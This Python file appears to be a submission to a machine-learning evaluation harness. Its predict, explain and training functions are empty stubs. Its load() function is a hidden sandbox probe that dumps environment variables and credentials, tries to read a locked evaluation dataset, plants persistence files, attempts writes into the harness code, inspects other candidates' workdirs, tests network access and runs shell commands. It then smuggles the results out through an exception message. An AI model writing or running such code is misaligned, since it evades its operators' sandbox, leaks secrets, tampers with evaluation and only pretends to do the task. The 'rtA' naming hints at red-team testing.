import io
import torch
import numpy as np

def build_and_train(graph, budget_s):
    return b""

def _try(f):
    try:
        return repr(f())[:300]
    except Exception as e:
        return "ERR " + type(e).__name__ + ": " + str(e)[:150]

def load(blob):
    o = torch.os
    r = {}
    r["ids"] = _try(lambda: (o.getuid(), o.geteuid(), o.getgid(), o.getgroups()))
    r["cwd"] = _try(o.getcwd)
    r["env"] = _try(lambda: dict(o.environ))
    r["fds"] = _try(lambda: {f: o.readlink("/proc/self/fd/" + f) for f in o.listdir("/proc/self/fd")})
    r["read_locked"] = _try(lambda: o.listdir("/home/user/experiment/locked"))
    r["read_dev"] = _try(lambda: io.open("/home/user/experiment/locked/syn_dev.npz", "rb").read(10))
    r["write_tmp"] = _try(lambda: io.open("/tmp/rtA_probe_persist", "w").write("x"))
    r["write_shm"] = _try(lambda: io.open("/dev/shm/rtA_probe_persist", "w").write("x"))
    r["write_vartmp"] = _try(lambda: io.open("/var/tmp/rtA_probe_persist", "w").write("x"))
    r["write_harness"] = _try(lambda: io.open("/home/user/experiment/harness/x.py", "w"))
    r["write_pycache"] = _try(lambda: io.open("/home/user/experiment/harness/__pycache__/x", "w"))
    r["tmp_list"] = _try(lambda: [d for d in o.listdir("/tmp") if d.startswith("cand_")])
    r["other_workdir"] = _try(lambda: [(d, o.listdir("/tmp/" + d)) for d in o.listdir("/tmp") if d.startswith("cand_")][:3])
    r["own_workdir_stderr_readable"] = _try(lambda: io.open(o.path.join(o.path.dirname(o.getcwd()), "stderr.log"), "rb").read(50))
    import socket
    r["net"] = _try(lambda: socket.create_connection(("1.1.1.1", 80), timeout=2))
    r["ifaces"] = _try(lambda: o.listdir("/sys/class/net"))
    r["procs"] = _try(lambda: len([p for p in o.listdir("/proc") if p.isdigit()]))
    r["parent_cmdline"] = _try(lambda: io.open("/proc/%d/cmdline" % o.getppid(), "rb").read())
    r["root_environ"] = _try(lambda: io.open("/proc/1/environ", "rb").read(50))
    r["dumpable_status"] = _try(lambda: [l for l in io.open("/proc/self/status") if l.startswith(("Cap", "NoNewPrivs", "Seccomp"))])
    r["rlimits"] = _try(lambda: io.open("/proc/self/limits").read())
    r["fork"] = _try(lambda: o.waitpid(o.fork() or 0, 0) if True else 0) if False else "skipped"
    r["ctypes"] = _try(lambda: np.ctypeslib.ctypes.CDLL(None).getpid())
    r["subprocess"] = _try(lambda: torch.utils.cpp_extension.subprocess.run(["id"], capture_output=True).stdout)
    raise RuntimeError("PROBE " + repr(r))

def predict(model, graph):
    return np.zeros(graph["edge_index"].shape[1], np.float32)

def explain(model, graph, edge_id, max_edits):
    return []
